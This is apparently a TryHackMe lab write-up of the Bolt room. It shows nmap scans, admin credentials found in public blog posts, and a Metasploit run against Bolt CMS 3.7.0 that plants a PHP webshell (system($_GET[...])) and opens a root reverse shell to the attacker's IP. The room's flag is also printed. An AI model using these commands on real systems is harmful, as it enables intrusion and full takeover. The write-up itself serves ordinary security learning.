# TryHackMe — Bolt

A walkthrough of **Bolt** on TryHackMe: finding a CMS hidden on a non-standard port, picking up admin credentials that the site's own blog posts handed out for free, and using a public Metasploit module to turn an authenticated CMS login into a root shell.

| | |
|---|---|
| **Platform** | TryHackMe |
| **Room** | [Bolt](https://tryhackme.com/room/bolt) |
| **Difficulty** | Easy |
| **Category** | Linux |
| **Author** | MuhammadAnasRah |
| **Target IP** | `10.130.167.195` |
| **Attack box** | Kali Linux |
| **Connection** | TryHackMe OpenVPN |

---

## Table of Contents

- [Objective](#objective)
- [Setup](#setup)
- [Reconnaissance & Enumeration](#reconnaissance--enumeration)
- [Finding Credentials on the Site Itself](#finding-credentials-on-the-site-itself)
- [Vulnerability Analysis](#vulnerability-analysis)
- [Exploitation](#exploitation)
- [Flag](#flag)
- [Challenges Faced](#challenges-faced)
- [Key Takeaways](#key-takeaways)
- [Tools Used](#tools-used)
- [References](#references)

---

## Objective

Find and read `flag.txt` on a Linux box running the Bolt CMS. No separate privilege escalation stage here — the exploit chain itself lands directly as root, which is its own lesson about what happens when a web server process is left running with far more privilege than it needs.

## Setup

```bash
sudo openvpn <your-connection-file>.ovpn
ping -c 4 10.130.167.195
```

## Reconnaissance & Enumeration

```bash
nmap -sV 10.130.167.195
```

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.29 ((Ubuntu))
8000/tcp open  http    (PHP 7.2.32-1)
```


<img width="1718" height="878" alt="Nmap" src="https://github.com/user-attachments/assets/522e4ad7-5bae-484a-be1b-3a458f3fe807" />


Nmap couldn't confidently fingerprint port 8000 ("service unrecognized despite returning data"), but the raw response it captured told the real story — the HTTP headers and page title in that fingerprint dump read `Bolt | A hero is unleashed`, along with references to a `/bolt/` path and Bolt-branded CSS files. That's enough to identify it without guessing: this is a site running **Bolt CMS**, a PHP-based content management system, sitting on a non-default port.

## Finding Credentials on the Site Itself

Browsing to `http://10.130.167.195:8000` loaded a normal-looking blog homepage. The first post, written by someone signing off as "Jake (Admin)," was an introduction:

> "Hello Everyone, Welcome to this site, myself Jake and my username is **bolt**. I am still new to this CMS so it can take awhile for me to get used to this CMS but believe me I have some great content coming up for you all!"


<img width="1718" height="878" alt="username" src="https://github.com/user-attachments/assets/abe3c51c-fe97-4d6c-988b-cb851474951c" />


Username, confirmed, handed over in the body of a public blog post. A second post further down the page, titled "Message for IT Department," was even less careful:

> "Hey guys, i suppose this is our secret forum right? I posted my first message for our readers today but there seems to be a lot of freespace out there. Please check it out! my password is **boltadmin123** just incase you need it!"


<img width="1718" height="878" alt="password" src="https://github.com/user-attachments/assets/a1a81c5b-415c-4851-8df0-e211f6d156bc" />


Both the username and password for the admin account, posted publicly, under the mistaken belief that the blog was some kind of private internal forum. No enumeration tooling required for this part — just reading the page.

With Bolt CMS confirmed as the software in use, its admin login page sits at the well-documented default path `/bolt/login`:

```
http://10.130.167.195:8000/bolt/login
```


<img width="1718" height="878" alt="bolt login page" src="https://github.com/user-attachments/assets/32be5c2f-89d3-4c7f-a29a-ef530b02d72b" />


Logging in with `bolt` / `boltadmin123` worked immediately, and the admin dashboard confirmed the exact CMS version in its page title: **Bolt CMS 3.7.0**.

## Vulnerability Analysis

| Field | Details |
|---|---|
| **Vulnerability** | Authenticated arbitrary PHP file creation leading to remote code execution |
| **Affected software** | Bolt CMS 3.7.0 (and earlier 3.6.x releases) |
| **CVE** | [CVE-2025-34086](https://nvd.nist.gov/vuln/detail/CVE-2025-34086) |
| **Fixed in** | Bolt CMS 3.7.1 |
| **Requires** | A valid, authenticated account on the CMS — which the leaked credentials conveniently provided |

A quick search for "Bolt CMS 3.7.0 exploit" turned up a public write-up and exploit on [Packet Storm](https://packetstormsecurity.com/files/158243/Bolt-CMS-3.7.0-Authenticated-Remote-Code-Execution.html), and — more usefully — a ready-made Metasploit module: `exploit/unix/webapp/bolt_authenticated_rce`.

The vulnerability chain, once authenticated, works like this:

1. Bolt lets a logged-in user change their own username from the `/bolt/profile` page — and doesn't restrict that field to safe characters. Setting the username to a PHP snippet like `system($_GET['x'])` gets that string stored, verbatim, as if it were a plain username.
2. The CMS has a file/folder management feature under `/async/folder/rename` meant for renaming media files. It blocks `.php` as a file extension directly — but the restriction can be bypassed by the way the rename request is structured, using security tokens pulled from `/async/browse/cache/.sessions`.
3. By renaming a file so that the poisoned "username" string ends up written into a `.php` file inside the server's web-accessible `files/` directory, the attacker gets a PHP file on disk that runs whatever command is passed in through a GET parameter.
4. Visiting that file with `?x=id` (or whatever parameter name was used) executes shell commands on the server — authenticated remote code execution, achieved entirely through the admin panel's own legitimate features, misused.

## Exploitation

```bash
msfconsole
use exploit/unix/webapp/bolt_authenticated_rce
set username bolt
set password boltadmin123
set rhost 10.130.167.195
set uripath /bolt
set lhost 192.168.149.34
```

(My first attempt at `lhost` mistakenly used the *target's* IP instead of my own attacking machine's VPN IP — corrected before running.)

```bash
show options
run
```


<img width="1718" height="878" alt="Setting metasploit" src="https://github.com/user-attachments/assets/42f68257-4394-464d-aa28-ffdd4f44e391" />


```
[*] Started reverse TCP handler on 192.168.149.34:4444
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Successfully changed the /bolt/profile username to PHP $_GET variable "byjw".
[*] Found 3 potential token(s) for creating .php files.
[+] Deleted file faqayuvjl.php.
[+] Deleted file jkydpljucuob.php.
[+] Used token f43d1ef5d49a9edbf36a202f02 to create lvhwgxjp.php.
[*] Attempting to execute the payload via "/files/lvhwgxjp.php?byjw=`payload`"
[!] No response, may have executed a blocking payload!
[*] Command shell session 1 opened (192.168.149.34:4444 → 10.130.167.195:54984)
[+] Deleted file lvhwgxjp.php.
[+] Reverted user profile back to original state.
```


<img width="1718" height="878" alt="got the shell" src="https://github.com/user-attachments/assets/c178085d-47f8-4f67-90e7-d09d46056c82" />


The module's output tells almost the entire exploit story by itself: it tried a few candidate tokens before finding one that worked, created the malicious `.php` file, triggered it, and — notably — cleaned up after itself afterward, deleting the planted file and reverting the profile username back to normal. That cleanup step matters in a real engagement; leaving a web-executable shell file sitting in a client's `files/` directory after testing would be its own problem.

```
whoami
root
```

Landed straight on `root` — no separate privilege escalation stage needed. The web server process behind Bolt CMS on this box was simply running with root privileges, which is a serious misconfiguration on its own, independent of the CMS vulnerability that got me there in the first place.

## Flag

```
locate flag
```

This first attempt returned nothing useful — just a couple of unrelated Perl library files that happened to contain "flags" in their filename (`ss_flags.ph`, `waitflags.ph`). A reminder that `locate`/`find`-style searches on a real filename need a second look before assuming the first hit is the answer.

```
cd home
ls
```

```
bolt  composer-setup.php  flag.txt
```

```
cat flag.txt
THM{wh0_d035nt_l0ve5_b0l7_r1gh7?}
```


<img width="1718" height="878" alt="Flag" src="https://github.com/user-attachments/assets/14809099-8ea1-4842-b221-4c8bfb764580" />


**Flag: `THM{wh0_d035nt_l0ve5_b0l7_r1gh7?}`**

## Challenges Faced

| Problem | How I Handled It |
|---|---|
| Port 8000 didn't return a clean service name from Nmap | Looked at the raw HTTP response Nmap still captured in its fingerprint output — the page title and asset paths identified it as Bolt CMS even without a clean version banner |
| Set the wrong IP for `lhost` on my first attempt | Caught it while reviewing `show options` before running — `lhost` needs to be the attacking machine's own VPN interface IP, not the target's |
| `locate flag` returned irrelevant results | Didn't stop at the first hits — manually checked the home directory instead, which is the more reliable place to look on a CTF box anyway |

## Key Takeaways

- **A CMS doesn't have to be reachable on port 80 to be reachable at all.** Nmap's own fingerprinting — not a clean version banner, but the raw response data — was enough to identify Bolt CMS running on a completely non-standard port.
- **People leak their own credentials constantly, and a blog is not a private forum.** Both the admin username and password here came from two normal-looking blog posts. No cracking, no brute-forcing — just reading what was already public.
- **"Authenticated" vulnerabilities are not low-risk vulnerabilities.** CVE-2025-34086 requires a valid login, which sounds like it should limit the blast radius — but when credentials are this easy to obtain, "requires authentication" buys almost no real protection.
- **A legitimate admin feature, abused, is still remote code execution.** Nothing about this exploit involved a buffer overflow or memory corruption. It chained together an unrestricted username field and a file-rename endpoint with an incomplete extension blacklist — ordinary CMS features, used in a way their developers didn't anticipate.
- **Never run a web server as root.** The CMS vulnerability is what got the door open, but the reason it led straight to full root access — with no privilege escalation step at all — was a completely separate, more basic misconfiguration underneath it.

## Tools Used

- [Nmap](https://nmap.org/) — service enumeration and fingerprinting
- A web browser — reading the site's own content for leaked credentials
- [Metasploit Framework](https://www.metasploit.com/) (`exploit/unix/webapp/bolt_authenticated_rce`) — exploitation

## References

- [TryHackMe — Bolt](https://tryhackme.com/room/bolt)
- [CVE-2025-34086](https://nvd.nist.gov/vuln/detail/CVE-2025-34086)
- [Bolt CMS 3.7.0 — Authenticated Remote Code Execution (Packet Storm)](https://packetstormsecurity.com/files/158243/Bolt-CMS-3.7.0-Authenticated-Remote-Code-Execution.html)
- [Rapid7 — exploit/unix/webapp/bolt_authenticated_rce module details](https://www.rapid7.com/db/modules/exploit/unix/webapp/bolt_authenticated_rce)

---

*Part of an ongoing series of TryHackMe room writeups documenting my cybersecurity learning path.*

